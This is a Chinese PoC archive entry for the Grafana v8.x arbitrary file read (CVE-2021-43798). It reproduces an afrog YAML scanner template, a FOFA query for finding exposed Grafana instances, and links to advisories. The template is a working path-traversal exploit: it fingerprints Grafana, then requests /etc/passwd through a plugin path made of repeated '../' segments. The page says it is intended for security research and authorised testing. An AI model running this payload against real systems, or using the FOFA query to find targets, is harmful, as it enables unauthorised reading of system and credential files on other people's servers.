---
title: 'grafana-file-read: Grafana v8.x Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: grafana
product: Grafana
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/grafana-file-read.yaml
biupoc_url: https://poc.biu.life/ti/MJXe8uOvDkmZaI4EA3mr6KAqx98Y5kSke3Ydnf9W-Q55dAxGauoS9s6uM4edRlo4gbV2EIdCl4M9kZcDpHFWPGg94Nid
references:
- https://github.com/jas502n/Grafana-CVE-2021-43798
- https://pentest-tools.com/vulnerabilities-exploits/grafana-v8x-arbitrary-file-read_2187
- https://www.exploit-db.com/exploits/50581
- https://nvd.nist.gov/vuln/detail/CVE-2021-43798
- https://grafana.com/blog/2021/12/07/grafana-8.3.1-8.2.7-8.1.8-and-8.0.7-released-with-high-severity-security-fix/
- https://github.com/grafana/grafana/security/advisories/GHSA-8pjx-jj86-j47p
- https://hackerone.com/reports/1427086
- https://grafana.com/blog/an-update-on-0day-cve-2021-43798-grafana-directory-traversal/
- https://labs.detectify.com/security-guidance/how-i-found-the-grafana-zero-day-path-traversal-exploit-that-gave-me-access-to-your-logs/
- https://vk9-sec.com/grafana-8-3-0-directory-traversal-and-arbitrary-file-read-cve-2021-43798/
- https://www.sentinelone.com/vulnerability-database/cve-2021-43798/
- https://www.tenable.com/plugins/was/114999
- http://packetstormsecurity.com/files/165198/Grafana-Arbitrary-File-Reading.html
---

# grafana-file-read: Grafana v8.x Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/MJXe8uOvDkmZaI4EA3mr6KAqx98Y5kSke3Ydnf9W-Q55dAxGauoS9s6uM4edRlo4gbV2EIdCl4M9kZcDpHFWPGg94Nid) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Grafana
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

fofa: app="Grafana_Labs-公司产品"

## PoC

```yaml
id: grafana-file-read

info:
  name: Grafana v8.x Arbitrary File Read
  author: zan8in
  severity: high
  description: |-
    fofa: app="Grafana_Labs-公司产品"
  tags: grafana,file-read
  created: 2023/09/18

rules:
  r0:
    request:
      method: GET
      path: /login
    expression: response.status == 200 && response.body.bcontains(b'<title>Grafana</title>')
  r1:
    request:
      method: GET
      path: /public/plugins/welcome/../../../../../../../../../../../../../../../../../../../etc/passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_grafana-file-read-grafana-v8-x-arbitrary-file-read.yaml`](../../pocs/2025/2025_grafana-file-read-grafana-v8-x-arbitrary-file-read.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/grafana-file-read.yaml
- https://github.com/jas502n/Grafana-CVE-2021-43798
- https://pentest-tools.com/vulnerabilities-exploits/grafana-v8x-arbitrary-file-read_2187
- https://www.exploit-db.com/exploits/50581
- https://nvd.nist.gov/vuln/detail/CVE-2021-43798
- https://grafana.com/blog/2021/12/07/grafana-8.3.1-8.2.7-8.1.8-and-8.0.7-released-with-high-severity-security-fix/
- https://github.com/grafana/grafana/security/advisories/GHSA-8pjx-jj86-j47p
- https://hackerone.com/reports/1427086
- https://grafana.com/blog/an-update-on-0day-cve-2021-43798-grafana-directory-traversal/
- https://labs.detectify.com/security-guidance/how-i-found-the-grafana-zero-day-path-traversal-exploit-that-gave-me-access-to-your-logs/
- https://vk9-sec.com/grafana-8-3-0-directory-traversal-and-arbitrary-file-read-cve-2021-43798/
- https://www.sentinelone.com/vulnerability-database/cve-2021-43798/
- https://www.tenable.com/plugins/was/114999
- http://packetstormsecurity.com/files/165198/Grafana-Arbitrary-File-Reading.html
